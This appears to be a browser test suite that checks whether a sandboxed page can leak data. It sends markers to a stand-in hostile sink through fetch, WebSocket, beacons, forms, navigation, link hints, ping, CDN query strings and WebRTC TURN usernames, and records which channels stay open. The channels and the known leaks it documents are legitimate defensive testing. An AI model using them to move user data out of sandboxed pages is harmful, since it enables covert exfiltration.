// Claims B1 to B9 of the page contract (docs/page-contract.md, section 4.2; docs/threat-model.md):
// whether a page can send data out. Every "blocked" probe runs twice, in the sandboxed page and in a
// control document with no policy, where it must reach the sink: a probe that the control cannot
// complete proves nothing. B6 and B9 are the expected leaks: a failure of either means the browser
// closed the road, and the contract's network section can be tightened.

import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { networkInterfaces } from "node:os";
import type { Frame, Page } from "playwright";
import {
  Board,
  CONTROL,
  controlPage,
  HOSTILE,
  newAsk,
  probe,
  sleep,
  startWorld,
  stopWorld,
  violationsOf,
  type World,
} from "./harness.ts";
import type { TestAsk } from "./session.ts";

let world: World;
let ask: TestAsk;
let board: Board;
let frame: Frame;
let control: Page;

beforeAll(async () => {
  world = await startWorld();
  ask = await newAsk(world, "outbound");
  board = await Board.open(world, ask);
  frame = await board.pageFrame("rollout");
  control = await controlPage(world);
});
afterAll(async () => {
  await stopWorld(world);
});

let counter = 0;
const markers = (): { page: string; control: string } => {
  counter += 1;
  return { page: `pg${counter}q`, control: `ct${counter}q` };
};

type Probe = {
  readonly label: string;
  readonly name: string;
  readonly args: (marker: string) => unknown[];
};

const hostile = (path: string) => (marker: string) => [`https://${HOSTILE}/${path}?d=${marker}`];
/** A GET form replaces the query of its action, so the marker travels in the path. */
const inPath = (marker: string): unknown[] => [`https://${HOSTILE}/form/${marker}`];

/** Runs each probe in the page and in the control: the page must not reach the sink and the control must. */
async function blocked(target: Frame, probes: readonly Probe[]): Promise<void> {
  for (const item of probes) {
    const marker = markers();
    await probe(target, item.name, ...item.args(marker.page));
    await probe(control, item.name, ...item.args(marker.control));
    await sleep(250);
    expect(
      world.sink.seen(marker.control).length,
      `${item.label}: the control did not reach the sink, so the probe proves nothing`,
    ).toBeGreaterThan(0);
    expect(world.sink.seen(marker.page), `${item.label}: the page reached the sink`).toEqual([]);
  }
}

/** A board of an ask of its own: a second tab on one ask would take the first over. */
async function freshProbeFrame(): Promise<{ board: Board; frame: Frame }> {
  const fresh = await Board.open(world, await newAsk(world, "outbound-fresh"));
  return { board: fresh, frame: await fresh.pageFrame("rollout") };
}

function lanAddress(): string | null {
  for (const list of Object.values(networkInterfaces())) {
    for (const item of list ?? [])
      if (item.family === "IPv4" && !item.internal) return item.address;
  }
  return null;
}

describe("B: sending data out", () => {
  test("B1: fetch, XMLHttpRequest, WebSocket, EventSource and sendBeacon reach no host", async () => {
    await blocked(frame, [
      { label: "fetch", name: "fetch", args: hostile("x") },
      { label: "XMLHttpRequest", name: "xhr", args: hostile("x") },
      {
        label: "WebSocket",
        name: "websocket",
        args: (marker) => [`wss://${HOSTILE}/ws?d=${marker}`],
      },
      { label: "EventSource", name: "eventsource", args: hostile("events") },
      { label: "sendBeacon", name: "beacon", args: hostile("beacon") },
    ]);
  });

  test("B2: images, media, fonts, style sheets and scripts from another host are not requested", async () => {
    await blocked(frame, [
      { label: "img", name: "img", args: hostile("x.png") },
      { label: "video", name: "media", args: hostile("x.mp4") },
      { label: "link rel=stylesheet", name: "stylesheet", args: hostile("x.css") },
      { label: "script src", name: "script", args: hostile("x.js") },
      { label: "CSS url() and @font-face", name: "cssUrl", args: hostile("bg.png") },
      { label: "CSS @import", name: "cssImport", args: hostile("i.css") },
    ]);
  });

  test("B3: nested frames that load an address, object, embed and workers are refused", async () => {
    await blocked(frame, [
      { label: "iframe src", name: "iframe", args: hostile("frame") },
      { label: "iframe srcdoc with an image", name: "iframeSrcdoc", args: hostile("x.png") },
      { label: "object", name: "object", args: hostile("object") },
      { label: "embed", name: "embed", args: hostile("embed") },
    ]);
    const inPage = await probe(frame, "worker");
    const inControl = await probe(control, "worker");
    expect(inControl).toBe("ran");
    expect(inPage).not.toBe("ran");
    const env = await probe(frame, "env");
    expect(env.serviceWorker === false || env.origin === "null").toBe(true);
    // A srcdoc frame the page makes for itself does run, under the page's policy and sandbox:
    // frame-src does not cover it, so it can do nothing the page cannot (the image above was refused).
    expect(await probe(frame, "freshRealm", "srcdoc")).toStartWith("a child frame ran script");
  });

  test("B4: forms, popups, downloads, top navigation and modal dialogs are refused by the sandbox", async () => {
    const events: string[] = [];
    const onPage = (opened: Page) => events.push(`popup ${opened.url()}`);
    world.context.on("page", onPage);
    board.page.on("download", () => events.push("download"));
    board.page.on("dialog", (dialog) => {
      events.push("dialog");
      void dialog.dismiss();
    });
    const boardUrl = board.page.url();
    const tried: [string, (marker: string) => unknown[]][] = [
      ["form", inPath],
      ["form", (marker) => [...inPath(marker), "_blank"]],
      ["popup", hostile("popup")],
      ["blankLink", hostile("blank")],
      ["download", () => []],
      ["topNavigation", hostile("top")],
      ["modal", () => []],
    ];
    const pageMarkers: string[] = [];
    for (const [name, args] of tried) {
      const marker = markers().page;
      pageMarkers.push(marker);
      await probe(frame, name, ...args(marker));
    }
    await sleep(500);
    expect(events, `the sandboxed page caused: ${events.join(", ")}`).toEqual([]);
    expect(board.page.url()).toBe(boardUrl);
    expect(pageMarkers.flatMap((marker) => world.sink.seen(marker))).toEqual([]);

    // Controls: the same probes, each in a fresh unsandboxed document.
    world.sink.serve(
      "holder",
      '<!doctype html><title>holder</title><iframe src="/doc/probe"></iframe>',
    );
    const run = async (name: string, args: (marker: string) => unknown[], holder = false) => {
      const marker = markers().control;
      const page = await world.context.newPage();
      page.on("download", () => events.push("download"));
      page.on("dialog", (dialog) => {
        events.push("dialog");
        void dialog.dismiss();
      });
      await page.goto(`${CONTROL}/doc/${holder ? "holder" : "probe"}`);
      const target = holder ? page.frames()[1] : page;
      if (target === undefined) throw new Error("control frame missing");
      await target.waitForFunction(() => globalThis.probes);
      await probe(target, name, ...args(marker)).catch(() => "navigated away");
      await sleep(600);
      await page.close();
      return marker;
    };
    for (const [label, name, args, holder] of [
      ["form.submit()", "form", inPath, false],
      ["window.open", "popup", hostile("popup"), false],
      ["a target=_blank", "blankLink", hostile("blank"), false],
      ["top.location =", "topNavigation", hostile("top"), true],
    ] as const) {
      const marker = await run(name, args, holder);
      expect(
        world.sink.seen(marker).length,
        `control ${label}: did not reach the sink`,
      ).toBeGreaterThan(0);
    }
    await run("download", () => []);
    await run("modal", () => []);
    world.context.off("page", onPage);
    expect(events).toContain("download");
    expect(events).toContain("dialog");
    expect(events.some((line) => line.startsWith("popup"))).toBe(true);
  });

  test("B5: the frame cannot navigate itself away: the shell's frame-src stops it", async () => {
    world.sink.serve(
      "sandboxed-holder",
      '<!doctype html><title>holder</title><iframe sandbox="allow-scripts" src="/doc/probe"></iframe>',
    );
    for (const how of ["href", "replace", "assign", "open-self", "meta", "click", "data", "blob"]) {
      const marker = markers();
      const fresh = await freshProbeFrame();
      await probe(fresh.frame, "navigate", how, `http://${HOSTILE}/leak?d=${marker.page}`).catch(
        () => "navigated away",
      );
      await sleep(300);
      const violation = (await fresh.board.violations()).find((line) =>
        line.startsWith("frame-src"),
      );
      await fresh.board.close();

      const holder = await world.context.newPage();
      await holder.goto(`${CONTROL}/doc/sandboxed-holder`);
      const inner = holder.frames()[1];
      if (inner === undefined) throw new Error("control frame missing");
      await inner.waitForFunction(() => globalThis.probes);
      await probe(inner, "navigate", how, `http://${HOSTILE}/leak?d=${marker.control}`).catch(
        () => "navigated away",
      );
      await sleep(500);
      await holder.close();

      expect(
        world.sink.seen(marker.control).length,
        `${how}: the control did not reach the sink`,
      ).toBeGreaterThan(0);
      expect(world.sink.seen(marker.page), `${how}: the page reached the sink`).toEqual([]);
      expect(violation, `${how}: the shell reported no frame-src violation`).toBeDefined();
    }

    // To the shell's own origin outside /p/: stopped by frame-src before any request.
    const inside = await freshProbeFrame();
    const target = inside.board.url(`/b/${inside.board.ask.askId}?d=inside`);
    await probe(inside.frame, "navigate", "href", target).catch(() => "navigated away");
    await sleep(300);
    expect((await inside.board.violations()).some((line) => line.startsWith("frame-src"))).toBe(
      true,
    );
    expect(world.requested).not.toContain(target);
    await inside.board.close();

    // To another address under /p/: frame-src allows it, the server refuses, and the browser will not
    // show the refusal in a frame (frame-ancestors 'none'). A page can only ask for a ticket it lacks.
    const within = await freshProbeFrame();
    const unknown = within.board.url("/p/not-a-ticket");
    await probe(within.frame, "navigate", "href", unknown).catch(() => "navigated away");
    await sleep(300);
    expect(world.requested).toContain(unknown);
    expect(within.board.page.frames()[1]?.url().startsWith("chrome-error")).toBe(true);
    await within.board.close();
  });

  test("B6 (expected leak: if this fails the browser closed the road, see R-1): a CDN address carries whatever path and query the page writes", async () => {
    const secret = "ANSWER-the-user-typed";
    const tries: [string, string, string][] = [
      [
        "script, query",
        "script",
        `https://cdn.jsdelivr.net/npm/any-package@1.0.0/index.js?d=${secret}-1`,
      ],
      ["script, path", "script", `https://unpkg.com/any-package@1.0.0/${secret}-2/index.js`],
      [
        "style sheet, query",
        "stylesheet",
        `https://cdnjs.cloudflare.com/ajax/libs/x/1.0.0/x.css?d=${secret}-3`,
      ],
      [
        "import(), query",
        "moduleImport",
        `https://unpkg.com/any-package@1.0.0/index.mjs?d=${secret}-4`,
      ],
    ];
    for (const [label, name, url] of tries) {
      await probe(frame, name, url);
      await sleep(200);
      const marker = /ANSWER-the-user-typed-\d/.exec(url)?.[0] ?? "";
      const hit = world.sink.seen(marker).find((candidate) => candidate.via === "https");
      expect(hit, `${label}: the sink did not see ${url}`).toBeDefined();
    }
  });

  test("B7: side channels: prefetch, preload, modulepreload and ping are closed; preconnect and dns-prefetch cannot be seen by the sink", async () => {
    // Preconnect and dns-prefetch open a connection or ask the resolver and carry no path or query:
    // neither the page nor the control reaches the sink (the resolver rules replace DNS), so they are
    // recorded as "not shown closed" and the contract treats them as open. The others carry a path
    // and a query: the control must reach the sink and the page must not.
    const hints: [string, string, boolean][] = [
      ["preconnect", "", false],
      ["dns-prefetch", "", false],
      ["prefetch", "", true],
      ["preload", "script", true],
      ["modulepreload", "", true],
    ];
    for (const [rel, as, shownClosed] of hints) {
      const marker = markers();
      await probe(
        frame,
        "hint",
        rel,
        `https://${marker.page}.${HOSTILE}/h.js?d=${marker.page}`,
        as,
      );
      await probe(
        control,
        "hint",
        rel,
        `https://${marker.control}.${HOSTILE}/h.js?d=${marker.control}`,
        as,
      );
      expect(
        world.sink.seen(marker.page),
        `link rel=${rel} reached the sink from the page`,
      ).toEqual([]);
      if (shownClosed) {
        expect(
          world.sink.seen(marker.control).length,
          `link rel=${rel}: the control did not reach the sink`,
        ).toBeGreaterThan(0);
      }
    }
    const ping = markers();
    await probe(frame, "ping", `https://${HOSTILE}/ping?d=${ping.page}`);
    await probe(control, "ping", `https://${HOSTILE}/ping?d=${ping.control}`);
    await sleep(300);
    expect(
      world.sink.seen(ping.control).length,
      "ping: the control did not reach the sink",
    ).toBeGreaterThan(0);
    expect(world.sink.seen(ping.page), "an <a ping> reached the sink from the page").toEqual([]);
  });

  test("B9 (expected leak: if this fails the browser closed the road, tighten the network section): WebRTC reaches a host the page names, whatever the policy says", async () => {
    const udp = (): number => world.sink.hits.filter((hit) => hit.via === "udp").length;
    const lan = lanAddress();
    for (const address of ["127.0.0.1", ...(lan ? [lan] : [])]) {
      const stun = `stun:${address}:${world.sink.udpPort}`;
      let before = udp();
      await probe(control, "webrtc", stun);
      const controlPackets = udp() - before;
      before = udp();
      await probe(frame, "webrtc", stun);
      const pagePackets = udp() - before;
      expect(
        controlPackets,
        "control: no STUN packet arrived, so the probe proves nothing",
      ).toBeGreaterThan(0);
      expect(
        pagePackets,
        "the page sent no STUN packet: the leak this claim expects did not happen; re-read the contract's network section",
      ).toBeGreaterThan(0);
    }
    // Data, not only packets: the user name the page chose travels in clear text to the TURN server.
    const secret = "ANSWER-in-the-user-name";
    await probe(frame, "webrtc", `turn:127.0.0.1:${world.sink.udpPort}?transport=udp`, secret);
    const carried = world.sink.hits.filter((hit) => hit.via === "udp" && hit.url.includes(secret));
    expect(carried.length, "TURN: the user name did not reach the sink").toBeGreaterThan(0);
    // Chromium does not implement the page policy's `webrtc` directive.
    expect(
      world.consoleLines.find((line) => line.includes("directive 'webrtc'")),
      "Chromium did not complain about the webrtc directive: it may now be implemented; re-read the contract",
    ).toBeDefined();
  });

  test("B8: a request to a CDN carries no Referer", async () => {
    const delivery = await board.pageFrame("guarantee");
    await sleep(300);
    const loaded: string[] = await delivery.evaluate(() => globalThis.__loaded ?? []);
    const hit = world.sink.hits.findLast(
      (candidate) => candidate.url.includes("spike-lib@1.0.0") && candidate.via === "https",
    );
    expect(loaded.length).toBeGreaterThan(0);
    expect(hit).toBeDefined();
    expect(hit?.headers.referer).toBeUndefined();
    const marker = markers().control;
    await probe(control, "script", `https://cdn.jsdelivr.net/npm/x@1/x.js?d=${marker}`);
    const controlHit = world.sink.seen(marker).find((candidate) => candidate.via === "https");
    expect(
      controlHit?.headers.referer,
      "control: a default-policy document should send a Referer",
    ).toBeTruthy();
    expect(await violationsOf(delivery)).toEqual([]);
  });
});
